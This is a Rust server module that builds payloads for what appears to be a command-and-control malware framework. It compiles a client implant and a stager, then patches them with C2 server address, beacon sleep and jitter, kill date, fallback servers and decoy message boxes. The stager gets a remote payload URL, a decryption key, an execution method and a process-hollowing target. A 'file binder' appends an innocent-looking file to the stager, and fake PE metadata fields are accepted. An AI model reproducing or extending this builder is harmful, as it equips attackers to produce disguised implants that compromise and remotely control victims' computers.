use axum::{
    extract::{Path, State},
    http::{header, StatusCode},
    response::Response,
    Json,
};
use shared::models::builder::BuildRecord;
use crate::{state::AppState, error::{ApiError, ApiResult}, auth::OperatorInfo, db::log_activity};
use tokio::process::Command;

#[derive(Debug, serde::Deserialize)]
pub struct CreateBuildRequest {
    target: String,
    mode: String,
    config_json: String,
    artifact_path: Option<String>,
    artifact_size: Option<i64>,
    status: String,
}

#[derive(Debug, serde::Deserialize)]
#[allow(dead_code)]
pub struct TriggerBuildRequest {
    server_ip: String,
    server_port: String,
    server_name: String,
    sleep_interval: String,
    jitter_pct: String,
    build_target: String,
    pe_desc: String,
    pe_product: String,
    pe_company: String,
    pe_version: String,
    pe_icon: String,

    build_stager_too: bool,
    stager_url: String,
    payload_key: String,
    pub stager_exec: String,
    pub hollow_target: String,
    pub stager_debug: bool,
    pub kill_date: Option<u64>,
    pub fallback_ip: Option<String>,
    pub fallback_port: Option<String>,
    pub delay_execution: Option<u64>,
    pub msgbox_title: Option<String>,
    pub msgbox_message: Option<String>,
    pub msgbox_icon: Option<String>,
    pub bound_file: Option<String>,
    pub conditions: Option<Vec<serde_json::Value>>,
}

pub async fn create_build(
    operator: OperatorInfo,
    State(state): State<AppState>,
    Json(req): Json<CreateBuildRequest>,
) -> ApiResult<Json<serde_json::Value>> {
    sqlx::query(
        "INSERT INTO builds (target, mode, config_json, artifact_path, artifact_size, status, build_log) VALUES (?, ?, ?, ?, ?, ?, '')"
    )
    .bind(&req.target)
    .bind(&req.mode)
    .bind(&req.config_json)
    .bind(&req.artifact_path)
    .bind(req.artifact_size)
    .bind(&req.status)
    .execute(&state.db)
    .await?;

    log_activity(
        &state.db,
        None,
        &format!(
            "build_created {} {} by {}",
            req.target, req.mode, operator.username
        ),
        None,
    );
    Ok(Json(serde_json::json!({ "status": "ok" })))
}

pub async fn list_builds(
    _operator: OperatorInfo,
    State(state): State<AppState>,
) -> ApiResult<Json<Vec<BuildRecord>>> {
    use sqlx::Row;
    let rows = sqlx::query(
        "SELECT id, target, mode, config_json, artifact_path, artifact_size, status, build_log, created_at FROM builds ORDER BY id DESC LIMIT 20"
    )
    .fetch_all(&state.db)
    .await?;

    let builds: Vec<BuildRecord> = rows
        .iter()
        .map(|row| BuildRecord {
            id: row.get("id"),
            target: row.get("target"),
            mode: row.get("mode"),
            config_json: row.get("config_json"),
            artifact_path: row.get("artifact_path"),
            artifact_size: row.get("artifact_size"),
            status: row.get("status"),
            build_log: row.get("build_log"),
            created_at: row.get("created_at"),
        })
        .collect();

    Ok(Json(builds))
}

pub async fn trigger_build(
    operator: OperatorInfo,
    State(state): State<AppState>,
    Json(req): Json<TriggerBuildRequest>,
) -> ApiResult<Json<serde_json::Value>> {
    let mode = "release".to_string();
    let config_json = serde_json::json!({
        "server_ip": req.server_ip,
        "server_port": req.server_port,
        "server_name": req.server_name,
        "sleep_interval": req.sleep_interval,
        "jitter_pct": req.jitter_pct,
    }).to_string();

    let res = sqlx::query(
        "INSERT INTO builds (target, mode, config_json, artifact_path, artifact_size, status, build_log) VALUES (?, ?, ?, NULL, NULL, 'building', '')"
    )
    .bind(&req.build_target)
    .bind(&mode)
    .bind(&config_json)
    .execute(&state.db)
    .await?;

    let build_id = res.last_insert_rowid();

    log_activity(
        &state.db,
        None,
        &format!(
            "build_triggered id: {} target: {} by {}",
            build_id, req.build_target, operator.username
        ),
        None,
    );

    // Spawn background compilation task
    let db = state.db.clone();
    tokio::spawn(async move {
        let _ = run_background_build(build_id, req, db).await;
    });

    Ok(Json(serde_json::json!({
        "status": "ok",
        "build_id": build_id
    })))
}

pub async fn get_build_status(
    _operator: OperatorInfo,
    State(state): State<AppState>,
    Path(id): Path<i64>,
) -> ApiResult<Json<serde_json::Value>> {
    use sqlx::Row;
    let row = sqlx::query("SELECT status, build_log, artifact_path, artifact_size FROM builds WHERE id = ?")
        .bind(id)
        .fetch_optional(&state.db)
        .await?;

    if let Some(r) = row {
        Ok(Json(serde_json::json!({
            "status": r.get::<String, _>("status"),
            "build_log": r.get::<String, _>("build_log"),
            "artifact_path": r.get::<Option<String>, _>("artifact_path"),
            "artifact_size": r.get::<Option<i64>, _>("artifact_size"),
        })))
    } else {
        Err(ApiError::NotFound("Build record not found".to_string()))
    }
}

pub async fn download_build(
    _operator: OperatorInfo,
    State(_state): State<AppState>,
    Path(filename): Path<String>,
) -> Response {
    // Sanitize filename to prevent directory traversal
    if filename.contains("..") || filename.contains('/') || filename.contains('\\') {
        return Response::builder()
            .status(StatusCode::BAD_REQUEST)
            .body(axum::body::Body::from("Invalid filename"))
            .unwrap();
    }

    let manifest_dir = env!("CARGO_MANIFEST_DIR");
    let payload_dir = std::path::PathBuf::from(manifest_dir).join("payload");
    let filepath = payload_dir.join(&filename);

    if !filepath.exists() {
        return Response::builder()
            .status(StatusCode::NOT_FOUND)
            .body(axum::body::Body::from("File not found"))
            .unwrap();
    }

    match tokio::fs::read(&filepath).await {
        Ok(bytes) => Response::builder()
            .status(StatusCode::OK)
            .header(header::CONTENT_TYPE, "application/octet-stream")
            .header(
                header::CONTENT_DISPOSITION,
                format!("attachment; filename=\"{filename}\""),
            )
            .body(axum::body::Body::from(bytes))
            .unwrap(),
        Err(_) => Response::builder()
            .status(StatusCode::INTERNAL_SERVER_ERROR)
            .body(axum::body::Body::from("Failed to read build file"))
            .unwrap(),
    }
}

async fn run_background_build(build_id: i64, req: TriggerBuildRequest, db: sqlx::SqlitePool) -> Result<(), ApiError> {
    let mut log_accumulator = String::new();

    // Helper to periodically/at checkpoints write current log & status
    let update_progress = |status: &str, path: Option<&str>, size: Option<i64>, logs: &str| {
        let db_clone = db.clone();
        let status = status.to_string();
        let path = path.map(String::from);
        let logs = logs.to_string();
        async move {
            let _ = sqlx::query(
                "UPDATE builds SET status = ?, artifact_path = ?, artifact_size = ?, build_log = ? WHERE id = ?"
            )
            .bind(status)
            .bind(path)
            .bind(size)
            .bind(logs)
            .bind(build_id)
            .execute(&db_clone)
            .await;
        }
    };

    update_progress("building", None, None, &log_accumulator).await;

    // 1. Locate Workspace Root
    let mut workspace_root = std::env::current_exe().unwrap_or_else(|_| std::env::current_dir().unwrap());
    loop {
        if workspace_root.join("client").exists() && workspace_root.join("server").exists() {
            break;
        }
        if !workspace_root.pop() {
            workspace_root = std::env::current_dir().unwrap();
            break;
        }
    }

    let manifest_dir = env!("CARGO_MANIFEST_DIR");
    let payload_dir = std::path::PathBuf::from(manifest_dir).join("payload");
    let templates_dir = payload_dir.join("templates");
    let _ = std::fs::create_dir_all(&templates_dir);

    log_accumulator.push_str("> Starting Template Patching Process...\n");
    if !req.pe_icon.is_empty() || !req.pe_desc.is_empty() {
        log_accumulator.push_str("  [!] Note: Custom PE Metadata (Icon/Desc) is ignored when using template patching.\n\n");
    }

    let rust_target = match req.build_target.as_str() {
        "windows-x86" => Some("i686-pc-windows-msvc"),
        "windows-x64" => None,
        "linux-x64" => Some("x86_64-unknown-linux-gnu"),
        "macos-x64" => Some("x86_64-apple-darwin"),
        _ => None,
    };
    
    let client_exe_name = if req.build_target.starts_with("windows") { "client.dll" } else { "libclient.so" };
    let stager_exe_name = if req.build_target.starts_with("windows") { "stager.exe" } else { "stager" };

    let client_template_path = templates_dir.join(client_exe_name);
    let stager_template_path = templates_dir.join(stager_exe_name);

    // 2. Build Client Template (if missing)
    if !client_template_path.exists() {
        log_accumulator.push_str("> Client Template not found. Compiling fallback template...\n");
        update_progress("building", None, None, &log_accumulator).await;

        let mut args = vec!["build".to_string(), "-p".into(), "client".into(), "--lib".into(), "--release".into()];
        if let Some(t) = rust_target {
            args.push("--target".into());
            args.push(t.into());
        }

        let out = Command::new("cargo")
            .args(&args)
            .current_dir(&workspace_root)
            .output()
            .await
            .map_err(|e| ApiError::Internal(e.to_string()))?;

        if !out.status.success() {
            log_accumulator.push_str("✗ Failed to compile client template\n");
            log_accumulator.push_str(&String::from_utf8_lossy(&out.stderr));
            update_progress("failed", None, None, &log_accumulator).await;
            return Err(ApiError::Internal("Client compile failed".into()));
        }

        let out_dir = "release";
        let built_exe = if let Some(t) = rust_target {
            workspace_root.join("target").join(t).join(out_dir).join(client_exe_name)
        } else {
            workspace_root.join("target").join(out_dir).join(client_exe_name)
        };

        if std::fs::copy(&built_exe, &client_template_path).is_err() {
            log_accumulator.push_str("✗ Failed to copy compiled client to templates directory\n");
            update_progress("failed", None, None, &log_accumulator).await;
            return Err(ApiError::Internal("Failed to copy client template".into()));
        }
        log_accumulator.push_str("✓ Client Template compiled and cached.\n\n");
    }

    // 3. Patch Client
    log_accumulator.push_str("> Patching Client binary configuration...\n");
    log_accumulator.push_str(&format!("  - Server: {}:{}\n", req.server_ip, req.server_port));
    log_accumulator.push_str(&format!("  - Sleep: {}s ({}% jitter)\n", req.sleep_interval, req.jitter_pct));
    let client_json = serde_json::json!({
        "server_ip": req.server_ip,
        "server_port": req.server_port,
        "server_name": req.server_name,
        "sleep_interval": req.sleep_interval,
        "jitter_pct": req.jitter_pct,
        "kill_date": req.kill_date,
        "fallback_ip": req.fallback_ip,
        "fallback_port": req.fallback_port,
        "delay_execution": req.delay_execution,
        "msgbox_title": req.msgbox_title,
        "msgbox_message": req.msgbox_message,
        "msgbox_icon": req.msgbox_icon,
        "conditions": req.conditions
    }).to_string();

    let mut client_bytes = tokio::fs::read(&client_template_path).await.map_err(|e| ApiError::Internal(e.to_string()))?;
    let client_magic = b"CUMSTER_CLI_CFG1";
    
    let mut config_pos = None;
    for (i, w) in client_bytes.windows(client_magic.len()).enumerate() {
        if w == client_magic {
            let after_magic = i + client_magic.len();
            if after_magic + 16 <= client_bytes.len() && client_bytes[after_magic..after_magic+16].iter().all(|&b| b == 0) {
                config_pos = Some(i);
                break;
            }
        }
    }
    
    if let Some(pos) = config_pos {
        let start = pos + client_magic.len();
        let payload_bytes = client_json.as_bytes();
        
        if payload_bytes.len() > 2048 {
            log_accumulator.push_str("✗ Client config JSON exceeds 2048 bytes\n");
            update_progress("failed", None, None, &log_accumulator).await;
            return Err(ApiError::Internal("Client config too large".into()));
        }
        
        client_bytes[start..start + payload_bytes.len()].copy_from_slice(payload_bytes);
        // zero remaining space
        for i in start + payload_bytes.len()..start + 2048 {
            client_bytes[i] = 0;
        }
        log_accumulator.push_str("✓ Client binary patched instantly.\n");
    } else {
        log_accumulator.push_str("✗ Magic bytes CUMSTER_CLI_CFG1 not found in client template.\n");
        update_progress("failed", None, None, &log_accumulator).await;
        return Err(ApiError::Internal("Client template magic not found".into()));
    }

    let client_download_name = format!("client_{build_id}.exe");
    let client_dest = payload_dir.join(&client_download_name);
    tokio::fs::write(&client_dest, &client_bytes).await.map_err(|e| ApiError::Internal(e.to_string()))?;
    
    let mut final_path = client_download_name;
    let mut final_size = client_bytes.len() as i64;

    if req.build_stager_too {
        log_accumulator.push_str("======================================\n");
        
        // 4. Build Stager Template (if missing)
        if !stager_template_path.exists() {
            log_accumulator.push_str("> Stager Template not found. Compiling fallback template...\n");
            update_progress("building", None, None, &log_accumulator).await;

            let args = vec![
                "build".to_string(),
                "-p".into(),
                "stager".into(),
                "--release".into(),
                "--config".into(),
                "build.rustflags=[\"--cfg\", \"stager_debug\"]".into()
            ];
            let out = Command::new("cargo")
                .args(&args)
                .current_dir(&workspace_root)
                .output()
                .await
                .map_err(|e| ApiError::Internal(e.to_string()))?;

            if !out.status.success() {
                log_accumulator.push_str("✗ Failed to compile stager template\n");
                log_accumulator.push_str(&String::from_utf8_lossy(&out.stderr));
                update_progress("failed", None, None, &log_accumulator).await;
                return Err(ApiError::Internal("Stager compile failed".into()));
            }

            let built_exe = workspace_root.join("target").join("release").join(stager_exe_name);
            if std::fs::copy(&built_exe, &stager_template_path).is_err() {
                log_accumulator.push_str("✗ Failed to copy compiled stager to templates directory\n");
                update_progress("failed", None, None, &log_accumulator).await;
                return Err(ApiError::Internal("Failed to copy stager template".into()));
            }
            log_accumulator.push_str("✓ Stager Template compiled and cached.\n\n");
        }

        // 5. Patch Stager
        log_accumulator.push_str("> Patching Stager binary configuration...\n");
        log_accumulator.push_str(&format!("  - Payload URL: {}\n", req.stager_url));
        log_accumulator.push_str(&format!("  - Exec Method: {}\n", req.stager_exec));
        let stager_config_str = format!(
            "{}|{}|{}|{}|{}|{}|{}",
            req.stager_url,
            req.payload_key,
            req.stager_exec,
            req.sleep_interval.parse::<u64>().unwrap_or(0),
            req.jitter_pct.parse::<u64>().unwrap_or(0),
            "", // host_header
            ""  // user_agent
        );

        let mut stager_bytes = tokio::fs::read(&stager_template_path).await.map_err(|e| ApiError::Internal(e.to_string()))?;
        let stager_magic = b"CUMSTER_STG_CFG1";
        
        let mut config_pos = None;
        for (i, w) in stager_bytes.windows(stager_magic.len()).enumerate() {
            if w == stager_magic {
                let after_magic = i + stager_magic.len();
                if after_magic + 16 <= stager_bytes.len() && stager_bytes[after_magic..after_magic+16].iter().all(|&b| b == 0) {
                    config_pos = Some(i);
                    break;
                }
            }
        }
        
        if let Some(pos) = config_pos {
            let start = pos + stager_magic.len();
            let payload_bytes = stager_config_str.as_bytes();
            
            if payload_bytes.len() > 1024 {
                log_accumulator.push_str("✗ Stager config JSON exceeds 1024 bytes\n");
                update_progress("failed", None, None, &log_accumulator).await;
                return Err(ApiError::Internal("Stager config too large".into()));
            }
            
            stager_bytes[start..start + payload_bytes.len()].copy_from_slice(payload_bytes);
            // zero remaining space
            for i in start + payload_bytes.len()..start + 1024 {
                stager_bytes[i] = 0;
            }
            update_progress("building", None, None, &log_accumulator).await;
            
            // -- File Binder Overlay --
            if let Some(bound_path) = &req.bound_file {
                if let Ok(bound_bytes) = tokio::fs::read(bound_path).await {
                    stager_bytes.extend_from_slice(&bound_bytes);
                    let size_bytes = (bound_bytes.len() as u64).to_le_bytes();
                    stager_bytes.extend_from_slice(&size_bytes);
                    stager_bytes.extend_from_slice(b"CUMBIND1");
                    log_accumulator.push_str(&format!("✓ Injected bound file overlay ({} bytes)\n", bound_bytes.len()));
                } else {
                    log_accumulator.push_str("✗ Failed to read bound file\n");
                }
            }
            log_accumulator.push_str("✓ Stager binary patched instantly.\n");
        } else {
            log_accumulator.push_str("✗ Magic bytes CUMSTER_STG_CFG1 not found in stager template.\n");
            update_progress("failed", None, None, &log_accumulator).await;
            return Err(ApiError::Internal("Stager template magic not found".into()));
        }

        let stager_download_name = format!("stager_{build_id}.exe");
        let stager_dest = payload_dir.join(&stager_download_name);
        tokio::fs::write(&stager_dest, &stager_bytes).await.map_err(|e| ApiError::Internal(e.to_string()))?;

        final_path = stager_download_name;
        final_size = stager_bytes.len() as i64;
    }

    log_accumulator.push_str("\n✓ Build process finished successfully!\n");
    update_progress("success", Some(&final_path), Some(final_size), &log_accumulator).await;

    Ok(())
}
